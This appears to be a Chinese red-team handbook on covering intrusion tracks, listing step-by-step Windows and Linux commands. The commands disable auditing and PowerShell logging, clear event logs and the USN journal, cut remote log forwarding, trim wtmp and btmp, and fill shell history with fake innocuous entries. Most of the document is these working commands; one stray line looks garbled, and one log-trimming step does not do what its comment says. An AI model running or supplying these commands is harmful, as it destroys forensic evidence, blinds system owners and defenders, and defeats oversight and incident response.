# 反溯源作业手册 · 逐条命令与复核

> 版本：`v1.1.92-wxcvm.73+` · 配合 [反溯源核心层](ANTI_FORENSICS_CORE.zh-CN.md) 使用

## 0. 开局三件事

1. **定档位**（`skills/redteam/opsec-hygiene.md`）：交付清理 / 反取证清理 / 不做。
2. **看采集面**：`redteam_forensics action=guard`，或手工跑
   `Get-Service`、`wecutil gr`（Windows）/ `systemctl list-units`、`grep '@@' /etc/rsyslog.d/*.conf`（Linux）。
   `abort` 就别从 shell 清——采集进程会把清除动作本身记下来。
3. **留回执**：每步记 `capability / 命令类别 / 返回码`。回执不是审计摆设，复核时要用它对 `residual`。

## 1. 顺序（不能反）

```
0 盘点 → 1 静默遥测 → 2 内存 → 3 日志 → 4 文件/历史
      → 5 文件系统一致性 → 6 索引/数据库 → 7 网络面 → 8 恢复 → 9 复核
```

`phase 1` 必须先做：审计策略、PowerShell 日志、Sysmon、WEF、远程转发不关，后面清完会被重新采集。

## 2. Windows

### 2.1 静默遥测（phase 1）

| 目标 | 命令 | 复核 |
|---|---|---|
| 审计策略（1102/104 的开关） | `auditpol /clear /y` | `auditpol /get /category:*` |
| PowerShell 脚本块/模块/转录 | `reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f`（ModuleLogging、Transcription 同理） | `reg query` 三项为 0 |
| Sysmon | `sc query sysmon64`；需要清则 `wevtutil cl Microsoft-Windows-Sysmon/Operational` | 通道记录数 |
| 事件转发 | `wecutil gr` | 有订阅 → 本地清空无效，先停订阅或改走离线 |
| WSUS/代理 | `netsh winhttp show proxy` | 与方案一致 |

### 2.2 日志通道（phase 3）

```powershell
$w = "$env:SystemRoot\System32\wevtutil.exe"
& $w cl Application
& $w cl System
& $w cl Security
& $w gli Security        # 复核：numberOfLogRecords 应为 0
```

- **不要删 `.evtx` 文件**：注册表与 EventLog 服务仍指向它，文件缺失比清空更显眼。
- 已删的补回来：`wevtutil im <manifest>` 重建通道。
- 顺序固定：`auditpol /clear` → `cl Security`，否则写出 1102；System 的 104 同理。

### 2.3 文件系统一致性（phase 5）

```cmd
fsutil usn queryjournal C:
fsutil usn deletejournal /d /n C:
fsutil usn createjournal m=33554432 a=1048576 C:
fsutil usn queryjournal C:      # 复核：Next Usn 回到低位
```

- timestomp 只能改 `$STANDARD_INFORMATION`；`$FILE_NAME` 与 USN 仍是旧值 → 报告里标 `si-fo-divergence`，不要写"已一致"。
- `cipher /w:C:\` 清空闲空间；SSD 上不保证，标 `copy-on-write-or-ssd`。

### 2.4 执行痕迹与索引（phase 6）

```cmd
del /q /s C:\Windows\Prefetch\*.pf
reg delete "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\AppCompatFlags\Compatibility Assistant\Store" /f
net stop dps /y & net stop sysmain /y & del /f /q "%WINDIR%\System32\sru\*" & net start dps /y
del /f /q "%LOCALAPPDATA%\ConnectedDevicesPlatform\*"
net stop wsearch /y & del /f /q "%PROGRAMDATA%\Microsoft\Search\Data\Applications\Windows\*" & net start wsearch /y
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist" /f
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs" /f
del /q /s "%APPDATA%\Microsoft\Windows\Recent\*"
del /q /s "%LOCALAPPDATA%\Microsoft\Windows\Explorer\thumbcache_*.db"
del /f /q "%LOCALAPPDATA%\Microsoft\Windows\Clipboard\*"
```

- `Amcache.hve` 本体保留：文件消失本身就是痕迹。
- SRUM / Search / ActivitiesCache 被服务锁住，先停服务；停不掉就标 `file-locked` 并写明需重启。

### 2.5 网络面（phase 7）

```cmd
ipconfig /flushdns
netsh interface ip delete arpcache
netsh wlan delete profile name=* i=*
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList\Profiles" /f
reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList\Signatures\Unmanaged" /f
reg delete "HKCU\Software\Microsoft\Terminal Server Client\Servers" /f
del /f /q "%LOCALAPPDATA%\Microsoft\Terminal Server Client\Cache\*"
reg delete "HKLM\SYSTEM\CurrentControlSet\Enum\USBSTOR" /f
```

- WLAN 档删除后无线要重连，属于可用性影响，先确认。
- `cmdkey /list` 里的保存凭据是身份证据，删除前确认交付是否需要。

### 2.6 内存（phase 2）

```cmd
powercfg /hibernate off
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Memory Management" /v ClearPageFileAtShutdown /t REG_DWORD /d 1 /f
del /q /s "%LOCALAPPDATA%\CrashDumps\*"
del /q /s "%PROGRAMDATA%\Microsoft\Windows\WER\ReportArchive\*"
```

`pagefile.sys` 在线不可删，只能设关机清零或离线处理。

## 3. Linux

### 3.1 远程转发（phase 1，必须先断）

```bash
grep -h '^[[:space:]]*[^#].*@@' /etc/rsyslog.conf /etc/rsyslog.d/*.conf 2>/dev/null
sed -i '/^[[:space:]]*[^#].*@@/d' /etc/rsyslog.conf /etc/rsyslog.d/*.conf 2>/dev/null
systemctl restart rsyslog 2>/dev/null || true
systemctl stop systemd-journal-upload 2>/dev/null; systemctl disable systemd-journal-upload 2>/dev/null
```

有 `@@` 就说明日志已经在收集器里了，本地清空只影响本地副本。

### 3.2 审计（phase 1）

```bash
auditctl -D
systemctl stop auditd; systemctl disable auditd
rm -f /var/log/audit/audit.log /var/log/audit/audit.log.*
auditctl -l          # 复核：空
```

顺序不能反：先删规则再停服务，否则"停服务"这次操作本身会被记进 audit.log。

### 3.3 登录记录（phase 4，**编辑不要删**）

```bash
# wtmp：按行裁剪后回写，保留其余会话
utmpdump /var/log/wtmp 2>/dev/null | awk 'NR>1' > /var/log/.w.tmp
utmpdump -r < /var/log/.w.tmp > /var/log/wtmp 2>/dev/null; rm -f /var/log/.w.tmp
last -f /var/log/wtmp | head            # 复核

# lastlog：稀疏文件，按 struct lastlog 原位清零（x86_64 292 字节）
dd if=/dev/zero of=/var/log/lastlog bs=1 seek=0 count=292 conv=notrunc

# btmp 同理
utmpdump /var/log/btmp 2>/dev/null | awk 'NR>1' > /var/log/.b.tmp
utmpdump -r < /var/log/.b.tmp > /var/log/btmp 2>/dev/null; rm -f /var/log/.b.tmp
```

整份删除会让 `last` 立刻显示 "wtmp begins ..." 空洞；只有一个用户没有登录记录、其他用户都有，也是信号。

### 3.4 日志与 journal（phase 3）

```bash
rm -f /var/log/auth.log /var/log/auth.log.* /var/log/secure /var/log/secure-*
rm -f /var/log/syslog /var/log/syslog.* /var/log/messages /var/log/messages-*
author=/var/log/audit  # 见 3.2

journalctl --rotate && journalctl --vacuum-time=1s && journalctl --rotate
journalctl --disk-usage          # 复核
journalctl --header 2>/dev/null | head -n 20   # 复核：序列号区间连续
```

`auth.log` 里 `Accepted publickey for ... from <操作者 IP>` 是最直接的溯源点。

### 3.5 命令历史（phase 4）

```bash
export HISTFILE=/dev/null; history -c 2>/dev/null
printf "%s\n" "ls -la" "cd /tmp" "ps aux" >> "${HOME}/.bash_history"
touch -d "2 days ago" "${HOME}/.bash_history" 2>/dev/null
rm -f ~/.zsh_history ~/.local/share/fish/fish_history ~/.sh_history
rm -f ~/.python_history ~/.node_repl_history ~/.lesshst ~/.viminfo ~/.wget-hsts
rm -f ~/.mysql_history ~/.psql_history ~/.sqlite_history
```

删成空文件比保留合理内容更像被人动过；回填只补无害条目，不编造未发生的操作。

### 3.6 网络与工具痕迹（phase 4/7）

```bash
rm -f ~/.ssh/known_hosts ~/.ssh/known_hosts.old     # 连接过的目标指纹
rm -f ~/.cache/httpx ~/.cache/nuclei ~/.cache/fscan ~/.cache/ffuf
find /tmp /var/tmp -maxdepth 3 -type f -delete
rm -rf /var/lib/systemd/coredump/* /var/crash/* /tmp/core*
find /var/lib/docker/containers -name "*-json.log" -delete 2>/dev/null
```

`~/.ssh/authorized_keys` 里的条目是持久化入口，删它属于交付清理，先确认是否自己放的。

### 3.7 包管理与启动项（phase 6）

```bash
rm -f /var/log/apt/history.log /var/log/apt/term.log /var/log/dpkg.log*
rm -rf ~/.cache/pip ~/.npm/_logs
ls -la /etc/ld.so.preload 2>/dev/null    # 存在即需确认
ls -la /etc/systemd/system /var/spool/cron/crontabs
```

## 4. 复核

```bash
# Linux
node scripts/forensics-probe.mjs --platform linux
last -f /var/log/wtmp | wc -l
journalctl --disk-usage
auditctl -l
ss -tanp | head

# Windows
node scripts/forensics-probe.mjs --platform windows
wevtutil gli Security
fsutil usn queryjournal C:
```

判定口径：

| 状态 | 含义 | 能不能写进报告 |
|---|---|---|
| `cleared` | 探针回显符合判据 | 可以 |
| `residual` | 还有残留，附回显原文 | 可以，但要写明是什么 |
| `unknown` | 没解析出来/权限不足 | **不能**当清除 |

## 5. 本机 OPSEC

```js
import { enumerateSelfTargets, planSelfHygiene } from './lib/redteam/anti-forensics/index.js'

const report = enumerateSelfTargets({ home: process.env.DSH_HOME, project: process.cwd() })
planSelfHygiene({ report, groups: ['session', 'cache', 'temp'], ageDays: 7 })
```

- 六组：`session`（`sessions/*.jsonl`）、`artifact`（`redteam/`、`runs/`）、`cache`、`shell`、`credential`（`.credentials.yaml`、`.env`）、`temp`；
- `groups` 取六组任意子集，全选即全量；`age_days` 只作用于 `session`；
- 本机链路口径见 `network-fingerprint.js`：出口一目标一个，UA 与 TLS/CH 同族，DNS 走 DoH 并关 ECS。

## 6. 执行核对

- 每步落回执：`capability / 命令类别 / 返回码`；
- 清完立刻跑 phase 9 探针：`residual` 附回显原文，`unknown` 重跑直到有判据；
- 改 WLAN / 凭据 / 证书前把原值写进回执，恢复走同一份回执；
- 事件转发在线时，本地清空的结论以 `wecutil gr` / `grep '@@'` 的输出为准；
- 报告里 `cleared` 只收探针判据通过的项。
